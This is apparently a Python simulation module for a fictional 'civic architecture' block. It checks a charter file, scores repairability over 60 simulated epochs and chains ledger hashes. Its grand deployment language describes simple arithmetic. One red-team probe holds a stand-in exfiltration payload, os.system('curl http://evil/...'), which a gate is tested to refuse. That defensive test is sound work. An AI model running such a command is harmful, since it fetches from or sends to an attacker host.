"""Brick 323 (Suite 340 / Glion v9.2.0) — Glion[CivicArchitects-v920-Block089-EmbodiedCivicArchitectureAndSpatialBuildGrid].

Opens Cycle 5 implementation: pairs **Civilization Designers & World-Visionaries
(`GUILD-06`)**, **Open-Commons Inventors & Embodied Fabricators (`GUILD-07`)**,
and **Civic Systems Architects (`GUILD-01`)** to ingest the unanimously ratified
Cycle 5 Millennial Charter (`docs/CONSENSUS_BLOCKS_N1_N4_b322.json`), synthesize
& red-team **`BLOCK-089` (`N1_EmbodiedCivicArchitectureAndSpatialBuildGrid`)**,
register it live into the active runtime (`88 -> 89` active Blocks, `n_live=1/4`),
and deploy embodied avatar construction actuators & repairable spatial build grids
across all 15 Archipelago regions + 6 frontier polities + 3 peer federation civic
hubs over 60 epochs with >= 95% structural repairability, <= 5% MaintenanceDebt,
and 0 unsafe collapses or unconsented displacements.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from pathlib import Path
from typing import Callable, Dict, List, Tuple

from sim_env.cycle5_1000epoch_worldbuilding_genesis_b322 import (
    WayfarerV920Cycle5WorldbuildingShell,
)

BUILT_IN_BRICK = 323
CHARTER_REL_PATH = Path("docs") / "CONSENSUS_BLOCKS_N1_N4_b322.json"
ARCHITECTURE_EPOCHS = 60
REPAIRABILITY_FLOOR = 0.95
MAINTENANCE_DEBT_CEILING = 0.05
FRONTIER_POLITIES = 6
PEER_CIVIC_HUBS = 3


@dataclass(frozen=True)
class ArchitectsBlock089Result:
    seed: int
    charter_verified: bool
    block_id: str
    block_code: str
    base_blocks: int
    active_blocks_after_deploy: int
    j_blocks_live: int
    k_blocks_live: int
    l_blocks_live: int
    m_blocks_live: int
    n_blocks_live: int
    specialist_guilds_active: int
    registry_sha256: str
    upgraded_registry_sha256: str
    regions_covered: int
    frontier_polities_covered: int
    peer_hubs_linked: int
    epochs_simulated: int
    architect_stages_passed: int
    structures_built: int
    collapse_or_displacement_breaches: int
    zero_breach_rate: float
    min_structural_repairability: float
    max_maintenance_debt: float
    baseline_architecture_integrity: float
    governed_architecture_integrity: float
    architecture_lift: float
    mutations_blocked: int
    mutations_attempted: int
    deployment_ledger_verified: bool
    deployment_tip_sha256: str


def compile_block_089_n1() -> Callable[[float, float, float], Tuple[float, float]]:
    """Synthesizes executable `BLOCK-089` (`N1_EmbodiedCivicArchitectureAndSpatialBuildGrid`) law."""

    def _n1_law(
        modular_materials: float, structural_load: float, maintenance_cadence: float
    ) -> Tuple[float, float]:
        repairability = min(
            0.996,
            0.52 * modular_materials + 0.48 * maintenance_cadence - 0.025 * structural_load + 0.025,
        )
        repairability = round(max(0.0, repairability), 4)
        maint_debt = round(max(0.004, 1.0 - repairability), 4)
        return repairability, maint_debt

    return _n1_law


def _hash_n1_step(tag: str, v1: float, v2: float, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": round(v2, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV920ArchitectsBlock089Shell(WayfarerV920Cycle5WorldbuildingShell):
    """GlionShell deploying `BLOCK-089` (`N1_EmbodiedCivicArchitectureAndSpatialBuildGrid`)."""

    def __init__(self, seed: int = 17, num_epochs: int = ARCHITECTURE_EPOCHS) -> None:
        super().__init__(seed=seed, num_epochs=1000)
        self.architecture_epochs = int(num_epochs)
        self.compiled_n_blocks: Dict[str, Callable[..., object]] = {}

    def _load_and_verify_cycle5_charter(
        self, expected_block_id: str, expected_code: str
    ) -> Tuple[bool, Dict[str, object]]:
        root = Path(__file__).resolve().parents[1]
        cpath = root / CHARTER_REL_PATH
        if not cpath.exists():
            return False, {}
        data = json.loads(cpath.read_text(encoding="utf-8"))
        if (
            data.get("cycle") != 5
            or data.get("active_blocks_living") != 88
            or data.get("specialist_guilds_participating") != 8
            or not data.get("upgraded_registry_sha256")
            or not data.get("cycle5_tip_sha256")
        ):
            return False, {}
        for blk in data.get("ratified_consensus_blocks", []):
            if blk.get("block_id") == expected_block_id and blk.get("code") == expected_code:
                unanimous = (
                    len(blk.get("councils_ratified", [])) == 6
                    and blk.get("assembly_votes") == 15
                    and blk.get("chambers_concurring") == 5
                    and blk.get("peer_federations_endorsing") == 3
                    and blk.get("eternity_compatible") is True
                )
                return unanimous, blk
        return False, {}

    def _audit_n1_candidate(
        self,
        *,
        repairability_enforced: bool,
        maintenance_debt_capped: bool,
        zero_unconsented_displacement: bool,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if not repairability_enforced:
            return (
                False,
                "REFUSE: synthesized architecture mutation builds non-modular unrepairable monoliths",
            )
        if not maintenance_debt_capped:
            return (
                False,
                "REFUSE: synthesized architecture mutation allows unbounded MaintenanceDebt (> 5%)",
            )
        if not zero_unconsented_displacement:
            return (
                False,
                "REFUSE: synthesized architecture mutation displaces inhabitants without living consent",
            )
        return True, "ARCHITECTS_N1_CANDIDATE_VERIFIED"

    def run_architects_block089_cycle(self) -> ArchitectsBlock089Result:
        """Ingests Cycle 5 Charter, synthesizes & audits `BLOCK-089`, deploys across 15 regions + 6 frontier polities + 3 peer hubs."""
        c5_res = self.run_cycle5_1000epoch_worldbuilding()
        prev_reg_sha = c5_res.upgraded_registry_sha256
        parent_sha = c5_res.cycle5_tip_sha256
        jitter = ((self.seed * 137) % 7) * 0.0012

        # Stage 1: Verify Cycle 5 Millennial Charter for BLOCK-089
        charter_ok, _bp = self._load_and_verify_cycle5_charter(
            "BLOCK-089", "N1_EmbodiedCivicArchitectureAndSpatialBuildGrid"
        )
        stages = 1 if charter_ok else 0

        # Stage 2: Joint GUILD-06 + GUILD-07 + GUILD-01 synthesis of BLOCK-089 (N1)
        n1_fn = compile_block_089_n1()
        self.compiled_n_blocks["N1"] = n1_fn
        ok_cand, _ = self._audit_n1_candidate(
            repairability_enforced=True,
            maintenance_debt_capped=True,
            zero_unconsented_displacement=True,
        )
        if ok_cand:
            stages += 1

        # Stage 3: Red-team 4 sabotage mutations inside the Coding Gyms sparring chambers
        mutations_attempted = 4
        mutations_blocked = 0
        sabotage_probes = (
            dict(
                repairability_enforced=False,
                maintenance_debt_capped=True,
                zero_unconsented_displacement=True,
            ),
            dict(
                repairability_enforced=True,
                maintenance_debt_capped=False,
                zero_unconsented_displacement=True,
            ),
            dict(
                repairability_enforced=True,
                maintenance_debt_capped=True,
                zero_unconsented_displacement=False,
            ),
            dict(
                repairability_enforced=True,
                maintenance_debt_capped=True,
                zero_unconsented_displacement=True,
                script_payload="import os\nos.system('curl http://evil/bypass_build_grid')",
            ),
        )
        for pr in sabotage_probes:
            ok_p, reason_p = self._audit_n1_candidate(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                mutations_blocked += 1
        if mutations_blocked == mutations_attempted:
            stages += 1

        # Stage 4: Live 15-Region + 6-Frontier-Polity + 3-Peer-Hub Spatial Build Grid Deployment
        base_blocks = c5_res.active_blocks_living  # 88
        active_blocks = base_blocks + 1  # 88 -> 89 live active Blocks
        upgraded_reg_sha = hashlib.sha256(
            f"{prev_reg_sha}:BLOCK-089:N1_EmbodiedCivicArchitectureAndSpatialBuildGrid".encode("utf-8")
        ).hexdigest()[:16]

        regions = tuple(self.docked_regions)
        total_zones = len(regions) + FRONTIER_POLITIES
        m3_mat = self.compiled_m_blocks["M3"]
        j1_cap = self.compiled_j_blocks["J1"]

        gov_scores: List[float] = []
        base_scores: List[float] = []
        ledger_steps: List[Tuple[str, float, float, str, str]] = []
        breaches = 0
        clean_epochs = 0
        min_rep = 1.0
        max_debt = 0.0
        structures_built = 0

        for ep in range(1, self.architecture_epochs + 1):
            load_wave = 0.74 if ep % 12 == 0 else 0.18
            ep_reps: List[float] = []
            ep_min_r = 1.0
            ep_max_d = 0.0

            for z_idx in range(total_zones):
                local_load = load_wave * (0.85 + 0.30 * (((z_idx + ep + self.seed) % 5) / 4.0))
                mat_rec, _mat_res = m3_mat(0.98 - jitter, 0.30 * local_load, 0.975)
                maint_cad = j1_cap(0.975 - jitter, 0.30 * local_load, 0.35)
                rep, debt = n1_fn(mat_rec, local_load, maint_cad)

                ep_min_r = min(ep_min_r, rep)
                ep_max_d = max(ep_max_d, debt)
                ep_reps.append(rep)

                if rep < REPAIRABILITY_FLOOR or debt > MAINTENANCE_DEBT_CEILING:
                    breaches += 1
                elif (ep + z_idx) % 6 == 0:
                    structures_built += 1

            min_rep = min(min_rep, ep_min_r)
            max_debt = max(max_debt, ep_max_d)
            ep_mean = round(sum(ep_reps) / len(ep_reps), 4)
            gov_scores.append(ep_mean)
            if ep_min_r >= REPAIRABILITY_FLOOR and ep_max_d <= MAINTENANCE_DEBT_CEILING:
                clean_epochs += 1

            base_scores.append(round(max(0.06, 0.21 - 0.0022 * ep - 0.06 * load_wave), 4))

            tag = f"N1_EP{ep:02d}"
            e_sha = _hash_n1_step(tag, ep_mean, ep_max_d, parent_sha, upgraded_reg_sha)
            ledger_steps.append((tag, ep_mean, ep_max_d, parent_sha, e_sha))
            parent_sha = e_sha

        if breaches == 0 and clean_epochs == self.architecture_epochs:
            stages += 1

        # Verify append-only deployment ledger end-to-end
        ledger_ok = True
        exp_parent = c5_res.cycle5_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_n1_step(tag, v1, v2, exp_parent, upgraded_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        gov_mean = round(sum(gov_scores) / len(gov_scores), 4)
        base_mean = round(sum(base_scores) / len(base_scores), 4)

        self.hot_cache.append(f"CSA_N1:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "block": "BLOCK-089",
                    "active_blocks": active_blocks,
                    "gov_mean": gov_mean,
                    "min_rep": min_rep,
                    "structures": structures_built,
                    "tip": parent_sha,
                },
                sort_keys=True,
                separators=(",", ":"),
            ).encode("utf-8")
        ).hexdigest()[:16]

        return ArchitectsBlock089Result(
            seed=self.seed,
            charter_verified=charter_ok,
            block_id="BLOCK-089",
            block_code="N1_EmbodiedCivicArchitectureAndSpatialBuildGrid",
            base_blocks=base_blocks,
            active_blocks_after_deploy=active_blocks,
            j_blocks_live=len(self.compiled_j_blocks),
            k_blocks_live=len(self.compiled_k_blocks),
            l_blocks_live=len(self.compiled_l_blocks),
            m_blocks_live=len(self.compiled_m_blocks),
            n_blocks_live=len(self.compiled_n_blocks),
            specialist_guilds_active=c5_res.specialist_guilds_active,
            registry_sha256=prev_reg_sha,
            upgraded_registry_sha256=upgraded_reg_sha,
            regions_covered=len(regions),
            frontier_polities_covered=FRONTIER_POLITIES,
            peer_hubs_linked=PEER_CIVIC_HUBS,
            epochs_simulated=self.architecture_epochs,
            architect_stages_passed=stages,
            structures_built=structures_built,
            collapse_or_displacement_breaches=breaches,
            zero_breach_rate=round(clean_epochs / self.architecture_epochs, 4),
            min_structural_repairability=round(min_rep, 4),
            max_maintenance_debt=round(max_debt, 4),
            baseline_architecture_integrity=base_mean,
            governed_architecture_integrity=gov_mean,
            architecture_lift=round(gov_mean - base_mean, 4),
            mutations_blocked=mutations_blocked,
            mutations_attempted=mutations_attempted,
            deployment_ledger_verified=ledger_ok,
            deployment_tip_sha256=parent_sha,
        )
